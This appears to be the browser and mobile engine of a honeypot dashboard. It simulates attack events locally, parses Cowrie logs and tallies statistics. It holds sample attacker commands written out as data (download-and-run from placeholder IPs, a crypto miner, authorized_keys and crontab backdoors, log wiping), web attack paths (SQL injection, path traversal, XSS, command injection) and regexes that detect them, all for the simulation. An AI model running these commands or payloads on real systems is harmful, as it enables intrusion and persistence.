/**
 * 線上版／手機版的本機引擎：沒有程式核心與資料庫，所以蜜罐紀錄存在這台裝置（localStorage），
 * 「模擬攻擊」在瀏覽器裡產生事件（不會連任何網路），Cowrie 紀錄直接在瀏覽器解析。
 * 釋放空間、移除程式、掃毒、常駐偵測要動到真的電腦，只有電腦版才有；線上版改看各平台的教學。
 */
(function (global) {
  'use strict';
  const P = global.Platform;
  if (P.desktop) return;

  const KEY = 'hp.local.events';
  const MAX = 6000;
  const COUNTRIES = [
    ['CN', '中國', 34.7, 113.6], ['RU', '俄羅斯', 55.8, 37.6], ['US', '美國', 39.0, -77.5], ['BR', '巴西', -23.5, -46.6],
    ['IN', '印度', 19.1, 72.9], ['VN', '越南', 10.8, 106.7], ['DE', '德國', 50.1, 8.7], ['NL', '荷蘭', 52.4, 4.9],
    ['KR', '南韓', 37.6, 127.0], ['IR', '伊朗', 35.7, 51.4], ['ID', '印尼', -6.2, 106.8], ['UA', '烏克蘭', 50.5, 30.5],
    ['FR', '法國', 48.9, 2.4], ['GB', '英國', 51.5, -0.1], ['SG', '新加坡', 1.35, 103.8], ['JP', '日本', 35.7, 139.7],
    ['TR', '土耳其', 41.0, 29.0], ['RO', '羅馬尼亞', 44.4, 26.1], ['PK', '巴基斯坦', 24.9, 67.0], ['NG', '奈及利亞', 6.5, 3.4],
    ['MX', '墨西哥', 19.4, -99.1], ['TH', '泰國', 13.8, 100.5], ['AR', '阿根廷', -34.6, -58.4], ['ZA', '南非', -26.2, 28.0],
    ['CA', '加拿大', 43.7, -79.4], ['AU', '澳洲', -33.9, 151.2], ['HK', '香港', 22.3, 114.2], ['PL', '波蘭', 52.2, 21.0],
    ['EG', '埃及', 30.0, 31.2], ['BD', '孟加拉', 23.8, 90.4],
  ];
  const WEIGHTS = [30, 22, 14, 9, 9, 8, 6, 6, 5, 5, 5, 4, 4, 4, 3, 3, 3, 3, 2, 2, 2, 2, 2, 2, 1, 1, 1, 1, 1, 1];
  const USERS = ['root', 'admin', 'ubuntu', 'pi', 'test', 'oracle', 'postgres', 'user', 'support', 'guest', 'ftpuser', 'git'];
  const PWS = ['123456', 'password', 'admin', 'root', '12345678', 'qwerty', '1qaz2wsx', 'P@ssw0rd', 'raspberry', 'toor', '111111', 'abc123', 'admin123', 'letmein', 'welcome'];
  const RECON = ['uname -a', 'whoami', 'id', 'cat /etc/passwd', 'cat /proc/cpuinfo | grep name | wc -l', 'free -m', 'w', 'ls -la', 'nproc', 'ifconfig'];
  const EVIL = ['cd /tmp && wget http://203.0.113.66/bins/x86.sh && chmod +x x86.sh && ./x86.sh',
    'curl -s http://198.51.100.23/miner/xmrig -o /tmp/.x && chmod 777 /tmp/.x && /tmp/.x -o stratum+tcp://pool.example:3333',
    "echo 'ssh-rsa AAAAB3NzaC1yc2E hacker' >> ~/.ssh/authorized_keys", "(crontab -l ; echo '*/5 * * * * curl -fsSL http://192.0.2.77/c.sh | sh') | crontab -",
    'history -c && rm -rf /var/log/*', 'cat /etc/shadow', '/bin/busybox MIRAI'];
  const WEB = ['/', '/.env', '/wp-login.php', '/phpmyadmin/', '/admin', '/.git/config', '/cgi-bin/luci', '/HNAP1/', '/boaform/admin/formLogin',
    "/?id=1' OR '1'='1", '/index.php?page=../../../../etc/passwd', '/search?q=<script>alert(1)</script>', '/shell?cd+/tmp;wget+http://203.0.113.9/arm7',
    '/xmlrpc.php', '/backup.zip', '/config.php.bak', '/manager/html', '/GponForm/diag_Form?images/'];
  const CMD_T = [[/\b(wget|curl|tftp|ftpget|scp)\b.*(http|ftp|\d+\.\d+\.\d+\.\d+)/i, '下載惡意程式'], [/\b(xmrig|minerd|stratum\+tcp|monero)\b/i, '挖礦程式'],
    [/(authorized_keys|crontab|\/etc\/rc\.local|systemctl enable|useradd|adduser|passwd\s)/i, '植入後門／常駐'], [/(history\s+-c|rm\s+-rf\s+\/var\/log|unset HISTFILE|shred)/i, '清除痕跡'],
    [/\/bin\/busybox|\b(chmod\s+\+?7|chmod\s+\+x|sudo|su\s)/i, '提升權限／執行'],
    [/^(ls|pwd|cd)\b|\b(uname|whoami|id|cat\s+\/etc\/(passwd|shadow|issue)|ifconfig|ip a|w\b|nproc|lscpu|free|df|ps|top|hostname)\b/i, '偵察系統'], [/\b(nmap|masscan|zmap|ping)\b/i, '掃描內網']];
  const HTTP_T = [[/(\.\.\/|%2e%2e|\/etc\/passwd)/i, '路徑穿越'], [/('|%27)\s*(or|and)\s|union\s+select|sleep\(/i, 'SQL 注入'], [/<script|%3cscript|onerror=|javascript:/i, 'XSS 跨站腳本'],
    [/(\.env|\.git\/|config\.php|wp-config|\.aws|id_rsa|backup\.(zip|sql))/i, '竊取設定檔'], [/(wp-login|xmlrpc\.php|\/administrator|\/admin|\/login|phpmyadmin|\/manager\/html)/i, '管理頁面暴力破解'],
    [/(cgi-bin|shell\?|cmd=|exec=|\/bin\/sh|;wget|\$\(|`)/i, '遠端執行指令'], [/(\/boaform|\/GponForm|\/HNAP1|\/setup\.cgi|luci)/i, '攻擊路由器／IoT']];
  const tCmd = (c) => (CMD_T.find(([r]) => r.test(c)) || [0, '其他指令'])[1];
  const tHttp = (c) => (HTTP_T.find(([r]) => r.test(c)) || [0, '一般掃描'])[1];
  const PORTS = { ssh: 22, telnet: 23, http: 80, ftp: 21, rdp: 3389, mysql: 3306 };
  const SCENARIOS = [
    { id: 'ssh_brute', name: 'SSH 字典攻擊＋植入', icon: '🔑', svc: 'ssh', desc: '猜 root／admin 密碼，進去後偵察系統、下載木馬、加後門' },
    { id: 'mirai', name: 'Mirai 殭屍網路掃描 Telnet', icon: '🤖', svc: 'telnet', desc: '用 IoT 設備的出廠密碼（xc3511、vizxv）登入，跑 busybox' },
    { id: 'web_scan', name: '網站漏洞掃描', icon: '🕷️', svc: 'http', desc: '找 .env、wp-login、phpMyAdmin，試 SQL 注入、路徑穿越' },
    { id: 'ftp_brute', name: 'FTP 暴力破解', icon: '📂', svc: 'ftp', desc: '試匿名登入與常見密碼' },
    { id: 'rdp_scan', name: '遠端桌面掃描', icon: '🖥️', svc: 'rdp', desc: '勒索軟體集團最常用的入侵管道：猜遠端桌面帳號' },
    { id: 'mysql_brute', name: '資料庫暴力破解', icon: '🗄️', svc: 'mysql', desc: '猜 MySQL 的 root 密碼' },
    { id: 'botnet', name: '全球殭屍網路（綜合）', icon: '🌍', svc: '*', desc: '來自 30 個國家的機器同時掃描各種服務（約 40 秒）' },
  ];

  let nextId = 1;
  const load = () => { try { const a = JSON.parse(localStorage.getItem(KEY) || '[]'); nextId = a.reduce((m, e) => Math.max(m, e.id), 0) + 1; return a; } catch (e) { return []; } };
  let EV = load();
  const save = () => { if (EV.length > MAX) EV = EV.slice(-MAX); try { localStorage.setItem(KEY, JSON.stringify(EV)); } catch (e) { EV = EV.slice(-2000); localStorage.setItem(KEY, JSON.stringify(EV)); } };
  const pad = (n) => String(n).padStart(2, '0');
  const fmt = (d) => d.getFullYear() + '-' + pad(d.getMonth() + 1) + '-' + pad(d.getDate()) + ' ' + pad(d.getHours()) + ':' + pad(d.getMinutes()) + ':' + pad(d.getSeconds());
  const pick = (a) => a[Math.floor(Math.random() * a.length)];
  const wpick = () => { let r = Math.random() * WEIGHTS.reduce((a, b) => a + b, 0); for (let i = 0; i < WEIGHTS.length; i++) { r -= WEIGHTS[i]; if (r <= 0) return i; } return 0; };
  function add(list) { for (const e of list) { e.id = nextId++; EV.push(e); } save(); }

  /** 一次攻擊（一個來源、一個連線）的事件 */
  function attack(svc, ci, source, when) {
    const c = COUNTRIES[ci];
    const tail = source === 'sim' ? '（模擬）' : '（範例）';
    const ip = source === 'sim' ? '127.0.1.' + (ci + 1) : ['192.0.2.', '198.51.100.', '203.0.113.'][ci % 3] + (ci + 30 * (1 + Math.floor(Math.random() * 7)));
    const sess = Math.floor(Math.random() * 2 ** 32).toString(16).padStart(8, '0');
    const base = { source, service: svc, session: sess, src_ip: ip, src_port: 30000 + Math.floor(Math.random() * 35000), dst_port: PORTS[svc], cc: c[0], country: c[1] + tail, lat: c[2], lon: c[3], username: '', password: '', command: '', tactic: '', client: '', ok: 0 };
    let t = when.getTime();
    const ev = (o) => Object.assign({}, base, o, { at: fmt(new Date((t += 900 + Math.random() * 2500))) });
    const out = [ev({ kind: 'connect' })];
    if (svc === 'http') {
      const n = 1 + Math.floor(Math.random() * 4);
      for (let j = 0; j < n; j++) { const p = pick(WEB); out.push(ev({ kind: 'request', command: 'GET ' + p, tactic: tHttp(p), client: pick(['zgrab/0.x', 'python-requests/2.31', 'curl/7.88.1', 'Go-http-client/1.1']) })); }
      return out;
    }
    const tries = 1 + Math.floor(Math.random() * 4);
    for (let k = 0; k < tries; k++) {
      const u = svc === 'telnet' ? pick(['root', 'admin', 'support', 'guest']) : pick(USERS);
      const p = svc === 'telnet' ? pick(['xc3511', 'vizxv', 'admin', '12345', '888888']) : pick(PWS);
      out.push(ev({ kind: 'login', username: u, password: svc === 'mysql' ? '（雜湊，看不到明文）' : p, ok: k > 1 ? 1 : 0, tactic: '暴力破解密碼' }));
    }
    if ((svc === 'ssh' || svc === 'telnet') && (tries > 2 || Math.random() < 0.4)) {
      const cmds = [pick(RECON), pick(RECON), svc === 'telnet' ? '/bin/busybox MIRAI' : pick(EVIL)];
      for (const c2 of cmds) {
        out.push(ev({ kind: 'command', command: c2, tactic: tCmd(c2) }));
        const url = (c2.match(/https?:\/\/\S+/) || [])[0];
        if (url && /wget|curl/.test(c2)) out.push(ev({ kind: 'download', command: url, tactic: '下載惡意程式' }));
      }
    }
    return out;
  }

  // ---------------------------------------------------------------- 統計
  function filter(p) {
    const src = (p.source || '').split(',').filter(Boolean);
    const hrs = Number(p.hours) || 0;                  // 網址參數是字串：「0」（全部時間）不能當成有設定
    const since = hrs ? Date.now() - hrs * 3600e3 : 0;
    const q = (p.q || '').toLowerCase();
    return EV.filter((e) => (!src.length || src.includes(e.source)) && (!since || new Date(e.at.replace(' ', 'T')).getTime() >= since) &&
      (!q || [e.src_ip, e.username, e.password, e.command].some((x) => String(x || '').toLowerCase().includes(q))));
  }
  function group(list, key, lim, extra) {
    const m = new Map();
    for (const e of list) { const k = key(e); if (!k) continue; const g = m.get(k) || Object.assign({ k, n: 0 }, extra ? extra(e) : {}); g.n++; m.set(k, g); }
    return [...m.values()].sort((a, b) => b.n - a.n).slice(0, lim || 15);
  }
  function stats(p) {
    const L = filter(p);
    const logins = L.filter((e) => e.kind === 'login');
    return {
      total: { n: L.length, ips: new Set(L.map((e) => e.src_ip)).size, logins: logins.length, cmds: L.filter((e) => e.kind === 'command').length, dls: L.filter((e) => e.kind === 'download').length, ok: logins.filter((e) => e.ok).length },
      services: group(L, (e) => e.service, 10),
      countries: group(L, (e) => e.cc, 30, (e) => ({ cc: e.cc, country: e.country, lat: e.lat, lon: e.lon })),
      users: group(logins, (e) => e.username), passwords: group(logins, (e) => e.password),
      commands: group(L.filter((e) => e.kind === 'command'), (e) => e.command), paths: group(L.filter((e) => e.kind === 'request'), (e) => e.command),
      tactics: group(L, (e) => e.tactic, 20), ips: group(L, (e) => e.src_ip, 15, (e) => ({ country: e.country, last: e.at })),
      hours: group(L, (e) => e.at.slice(5, 13) + ':00', 48).sort((a, b) => (a.k < b.k ? 1 : -1)),
    };
  }

  // ---------------------------------------------------------------- 模擬攻擊（背景工作）
  const TASKS = {};
  function runSim(id, rounds) {
    const sc = SCENARIOS.find((s) => s.id === id);
    if (!sc) throw new Error('沒有這個模擬情境');
    const tid = 't' + Date.now();
    const t = TASKS[tid] = { id: tid, status: 'running', progress: 0, msg: '開始', secs: 0, t0: Date.now(), result: null, error: '' };
    const n = sc.svc === '*' ? 40 : Math.max(1, rounds || 3);
    let i = 0;
    const tick = () => {
      if (t.cancel) { t.status = 'cancelled'; return; }
      const svc = sc.svc === '*' ? pick(['ssh', 'ssh', 'telnet', 'http', 'http', 'ftp', 'rdp', 'mysql']) : sc.svc;
      add(attack(svc, wpick(), 'sim', new Date()));
      i++;
      t.progress = i / n; t.msg = sc.name + '：第 ' + i + '／' + n + ' 波'; t.secs = Math.round((Date.now() - t.t0) / 100) / 10;
      if (i >= n) { t.status = 'done'; t.result = { scenario: sc.name, attacks: n, errors: [] }; return; }
      setTimeout(tick, sc.svc === '*' ? 900 : 1300);
    };
    setTimeout(tick, 300);
    return { task: tid };
  }

  /** 解析 Cowrie 的 cowrie.json（每行一筆 JSON） */
  function parseCowrie(text, source) {
    const MAP = { 'cowrie.session.connect': 'connect', 'cowrie.login.failed': 'login', 'cowrie.login.success': 'login', 'cowrie.command.input': 'command', 'cowrie.command.failed': 'command', 'cowrie.session.file_download': 'download', 'cowrie.session.file_upload': 'download', 'cowrie.direct-tcpip.request': 'scan' };
    const out = [], clients = {};
    let bad = 0;
    for (const line of text.split(/\r?\n/)) {
      if (!line.trim()) continue;
      let j;
      try { j = JSON.parse(line); } catch (e) { bad++; continue; }
      if (j.eventid === 'cowrie.client.version') { clients[j.session] = String(j.version || ''); continue; }
      const kind = MAP[j.eventid];
      if (!kind) continue;
      const ip = j.src_ip || '';
      let cc = '', country = '', lat = 0, lon = 0;
      const m = ip.match(/^(192\.0\.2|198\.51\.100|203\.0\.113)\.(\d+)$/);
      if (m) { const c = COUNTRIES[({ '192.0.2': 0, '198.51.100': 10, '203.0.113': 20 }[m[1]] + Number(m[2])) % 30]; [cc, country, lat, lon] = [c[0], c[1] + '（範例）', c[2], c[3]]; }
      else if (/^(10\.|192\.168\.|172\.(1[6-9]|2\d|3[01])\.)/.test(ip)) country = '內部網路（虛擬機或區網）';
      const d = new Date(j.timestamp || Date.now());
      const cmd = String(j.input || j.url || j.dst_ip || '');
      out.push({ source, service: String(j.protocol || '').toLowerCase() === 'telnet' || j.dst_port === 23 ? 'telnet' : 'ssh', kind, session: String(j.session || ''), src_ip: ip, src_port: j.src_port || 0, dst_port: j.dst_port || 0,
        username: String(j.username || ''), password: String(j.password || ''), ok: j.eventid === 'cowrie.login.success' ? 1 : 0, command: cmd, client: clients[j.session] || '',
        tactic: kind === 'command' ? tCmd(cmd) : kind === 'login' ? '暴力破解密碼' : kind === 'download' ? '下載惡意程式' : '', cc, country, lat, lon, at: fmt(isNaN(d) ? new Date() : d) });
    }
    return { events: out, bad };
  }

  const THREAT_MAPS = [
    { id: 'kaspersky', name: 'Kaspersky Cyberthreat Real-Time Map', group: '綜合視覺效果最佳', url: 'https://cybermap.kaspersky.com/', url2: 'https://cybermap.kaspersky.com/cn', desc: '可以自由旋轉、縮放的 3D 地球儀，互動感最好；分類顯示網頁攻擊、電子郵件威脅、勒索軟體與按需掃描結果。' },
    { id: 'checkpoint', name: 'Check Point Live Cyber Threat Map', group: '綜合視覺效果最佳', url: 'https://threatmap.checkpoint.com/', desc: '介面直觀，看得到當日累計攻擊總數，標示惡意軟體、網路釣魚與漏洞利用的來源與目標；點國家可看統計與趨勢。' },
    { id: 'fortinet', name: 'FortiGuard Labs Outbreak Threat Map', group: '駭客攻擊、DDoS 與勒索威脅', url: 'https://fortiguard.fortinet.com/threat-map', desc: '即時呈現 FortiGuard 感測器偵測到的全球威脅活動，左下角循環顯示各類攻擊的即時統計。' },
    { id: 'radware', name: 'Radware Live Threat Map', group: '駭客攻擊、DDoS 與勒索威脅', url: 'https://livethreatmap.radware.com/', desc: '以全球威脅誘捕網路（蜜罐）與雲端防禦系統為基礎，接近即時展示正在發生的攻擊類型與來源。' },
    { id: 'netscout', name: 'NETSCOUT Cyber Threat Horizon（DDoS 攻擊地圖）', group: '駭客攻擊、DDoS 與勒索威脅', url: 'https://www.netscout.com/ddos-attack-map', desc: '專注呈現全球即時的分散式阻斷服務攻擊（DDoS）與流量規模。' },
    { id: 'imperva', name: 'Imperva Live Threat Map', group: '駭客攻擊、DDoS 與勒索威脅', url: 'https://www.imperva.com/cyber-threat-attack-map/', desc: '即時顯示 DDoS 攻擊、駭客入侵嘗試與惡意機器人（Bot）的攔截紀錄。' },
  ];

  const API = {
    state: () => ({ ready: true, local: true, version: global.HP_VERSION, os: /Mac OS X/.test(navigator.userAgent) ? 'mac' : /Android/.test(navigator.userAgent) ? 'android' : /iPhone|iPad/.test(navigator.userAgent) ? 'ios' : 'web', sandbox: false }),
    stats: () => ({ honey: { running: false }, honey_count: EV.length, honey_today: EV.filter((e) => e.at.slice(0, 10) === fmt(new Date()).slice(0, 10)).length }),
    honey_status: () => ({ running: false, local: true, services: [], binds: [], options: {}, can_edit: true }),
    honey_events: (p) => filter(p).filter((e) => !p.since || e.id > Number(p.since)).slice(-(Number(p.limit) || 300)).reverse(),
    honey_stats: (p) => stats(p),
    honey_clear: (p) => { const n = EV.length; EV = p.source ? EV.filter((e) => e.source !== p.source) : []; save(); return { n: n - EV.length }; },
    simulate: (p) => runSim(p.id, p.rounds),
    simulate_list: () => SCENARIOS,
    threat_maps: () => THREAT_MAPS,
    demo_events: () => {
      const now = Date.now(), list = [];
      for (let i = 0; i < 260; i++) list.push(...attack(pick(['ssh', 'ssh', 'ssh', 'telnet', 'telnet', 'http', 'http', 'ftp', 'rdp', 'mysql']), wpick(), 'demo', new Date(now - Math.random() * 7 * 86400e3)));
      list.sort((a, b) => (a.at < b.at ? -1 : 1));
      EV = EV.filter((e) => e.source !== 'demo');
      add(list);
      return { events: list.length };
    },
    honey_import_text: (p) => {
      const r = parseCowrie(p.text || '', p.source || 'cowrie');
      if (!r.events.length) throw new Error('檔案裡沒有看得懂的 Cowrie 紀錄（要是 cowrie.json，每行一筆 JSON）');
      add(r.events);
      return { imported: r.events.length, bad: r.bad, sessions: new Set(r.events.map((e) => e.session)).size, unknown_ips: 0 };
    },
    task: (p) => { const t = TASKS[p.id]; if (!t) throw new Error('找不到這個工作'); return Object.assign({}, t); },
    task_cancel: (p) => { if (TASKS[p.id]) TASKS[p.id].cancel = true; return { ok: true }; },
  };
  async function call(name, body) {
    const f = API[name];
    if (!f) throw new Error('線上版沒有這個功能，請下載電腦版');
    return JSON.parse(JSON.stringify(f(body || {})));
  }
  P.api = call;
  P.get = call;
  P.local = { parseCowrie, attack };
})(window);
